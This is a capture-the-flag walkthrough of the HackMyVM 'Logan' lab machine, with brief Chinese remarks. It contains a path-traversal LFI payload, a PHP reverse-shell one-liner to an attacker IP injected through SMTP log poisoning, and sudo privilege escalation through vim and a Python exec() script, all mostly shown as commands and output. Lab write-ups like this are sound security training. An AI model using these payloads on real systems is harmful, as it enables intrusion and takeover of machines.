---
date: 2025-02-28T19:40:51+08:00
title : 'HackMyVM-Logan'
categories:
  - Target Machine
tags:
  - hackmyvm
---

```text
$ nmap -sVC -O 192.168.31.230 -p 25,80 -o nmapscan/nmap_tcp

PORT   STATE SERVICE VERSION
25/tcp open  smtp    Postfix smtpd
|_smtp-commands: logan.hmv, PIPELINING, SIZE 10240000, VRFY, ETRN, STARTTLS, ENHANCEDSTATUSCODES, 8BITMIME, DSN, SMTPUTF8, CHUNKING
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=logan
| Subject Alternative Name: DNS:logan
| Not valid before: 2023-07-03T13:46:49
|_Not valid after:  2033-06-30T13:46:49
80/tcp open  http    Apache httpd 2.4.52 ((Ubuntu))
|_http-title: Site doesn't have a title (text/html).
|_http-server-header: Apache/2.4.52 (Ubuntu)
MAC Address: 08:00:27:F9:62:25 (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running: Linux 4.X|5.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5
OS details: Linux 4.15 - 5.19
Network Distance: 1 hop
Service Info: Host:  logan.hmv

$ gobuster dir -u http://logan.hmv/ -w /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt --random-agent -b 403,404 -x php,txt,html,zip
/images               (Status: 301) [Size: 307] [--> http://logan.hmv/images/]
/index.html           (Status: 200) [Size: 19038]
/css                  (Status: 301) [Size: 304] [--> http://logan.hmv/css/]
/js                   (Status: 301) [Size: 303] [--> http://logan.hmv/js/]
/javascript           (Status: 301) [Size: 311] [--> http://logan.hmv/javascript/]


$ wfuzz --hh 65 -c -w /usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-20000.txt -u http://logan.hmv/ -H "Host:FUZZ.logan.hmv"

Target: http://logan.hmv/
Total requests: 19966

=====================================================================
ID           Response   Lines    Word       Chars       Payload
=====================================================================

000000024:   200        62 L     101 W      1112 Ch     "admin"
```

![截图 1](assets/001.png)

```text
$ gobuster dir -u http://admin.logan.hmv/ -w /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt --random-agent -b 403,404 -x php,txt,html,zip
/index.html           (Status: 200) [Size: 1112]
/upload.php           (Status: 200) [Size: 306]
/javascript           (Status: 301) [Size: 323] [--> http://admin.logan.hmv/javascript/]
/payments             (Status: 301) [Size: 321] [--> http://admin.logan.hmv/payments/]
/payments.php         (Status: 200) [Size: 294]
```

![截图 2](assets/002.png)

```text
file=....//....//....//....//....//....//....//....//etc/passwd

/usr/share/wordlists/seclists/Fuzzing/LFI/LFI-gracefulsecurity-linux.txt
```

爆破一下

![截图 3](assets/003.png)

```text
$ nc admin.logan.hmv 25
220 logan.hmv ESMTP Postfix (Ubuntu)
EHLO kali
250-logan.hmv
250-PIPELINING
250-SIZE 10240000
250-VRFY
250-ETRN
250-STARTTLS
250-ENHANCEDSTATUSCODES
250-8BITMIME
250-DSN
250-SMTPUTF8
250 CHUNKING
MAIL FROM:kali@kali.kali
250 2.1.0 Ok
RCPT TO:www-data
250 2.1.5 Ok
DATA
354 End data with <CR><LF>.<CR><LF>
OK?
.
250 2.0.0 Ok: queued as 5F17A6014E
```

![截图 4](assets/004.png)

```text
$ nc admin.logan.hmv 25
220 logan.hmv ESMTP Postfix (Ubuntu)
EHLO kali
250-logan.hmv
250-PIPELINING
250-SIZE 10240000
250-VRFY
250-ETRN
250-STARTTLS
250-ENHANCEDSTATUSCODES
250-8BITMIME
250-DSN
250-SMTPUTF8
250 CHUNKING
MAIL FROM:ding<?php exec("bash -c 'bash -i >& /dev/tcp/192.168.31.187/1234 0>&1'");?>ding
501 5.1.7 Bad sender address syntax
^C

$ nc -lnvp 1234
listening on [any] 1234 ...
connect to [192.168.31.187] from (UNKNOWN) [192.168.31.230] 59946
bash: cannot set terminal process group (886): Inappropriate ioctl for device
bash: no job control in this shell

www-data@logan:/var/www/admin$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)

www-data@logan:/var/www/admin$ sudo -l
Matching Defaults entries for www-data on logan:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin,
    use_pty

User www-data may run the following commands on logan:
    (logan) NOPASSWD: /usr/bin/vim

www-data@logan:/var/www/admin$ sudo -u logan vim
:!bash
logan@logan:/var/www/admin$ id
uid=1000(logan) gid=1000(logan) groups=1000(logan),27(sudo),1002(administration)

logan@logan:~$ cat user.txt
User: ilovelogs

logan@logan:~$ sudo -l
Matching Defaults entries for logan on logan:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin,
    use_pty

User logan may run the following commands on logan:
    (root) NOPASSWD: /usr/bin/python3 /opt/learn_some_python.py
logan@logan:~$ ls -la /opt/learn_some_python.py
-rw------- 1 root root 132 Jul 18  2023 /opt/learn_some_python.py

logan@logan:~$ sudo /usr/bin/python3 /opt/learn_some_python.py
Welcome!!!

 The first you need to now is how to use print, please type print('hello')

bash
'Traceback (most recent call last):
  File "/opt/learn_some_python.py", line 3, in <module>
    exec(comand)
  File "<string>", line 1, in <module>
NameError: name 'bash' is not defined. Did you mean: 'hash'?
```

可以看到是直接执行的

```text
logan@logan:~$ sudo /usr/bin/python3 /opt/learn_some_python.py
Welcome!!!

 The first you need to now is how to use print, please type print('hello')

import os;os.system("/bin/bash")
root@logan:/home/logan# id
uid=0(root) gid=0(root) groups=0(root)
root@logan:/home/logan# cd
root@logan:~# ls -la
total 48
drwx------  5 root root 4096 Jul 17  2023 .
drwxr-xr-x 19 root root 4096 Jul  3  2023 ..
lrwxrwxrwx  1 root root    9 Jul 17  2023 .bash_history -> /dev/null
-rw-r--r--  1 root root 3106 Oct 15  2021 .bashrc
drwx------  3 root root 4096 Jul  3  2023 .launchpadlib
-rw-------  1 root root   20 Jul 17  2023 .lesshst
drwxr-xr-x  3 root root 4096 Jul  3  2023 .local
-rw-r--r--  1 root root  161 Jul  9  2019 .profile
-rw-r--r--  1 root root   66 Jul  4  2023 .selected_editor
-rw-r--r--  1 root root    0 Jul  3  2023 .sudo_as_admin_successful
-rw-------  1 root root  985 Jul 17  2023 .viminfo
-rw-r--r--  1 root root  169 Jul  3  2023 .wget-hsts
-rw-r--r--  1 root root   17 Jul 17  2023 root.txt
drwx------  3 root root 4096 Jul  4  2023 snap
root@logan:~# cat root.txt
Root: siuuuuuuuu
```
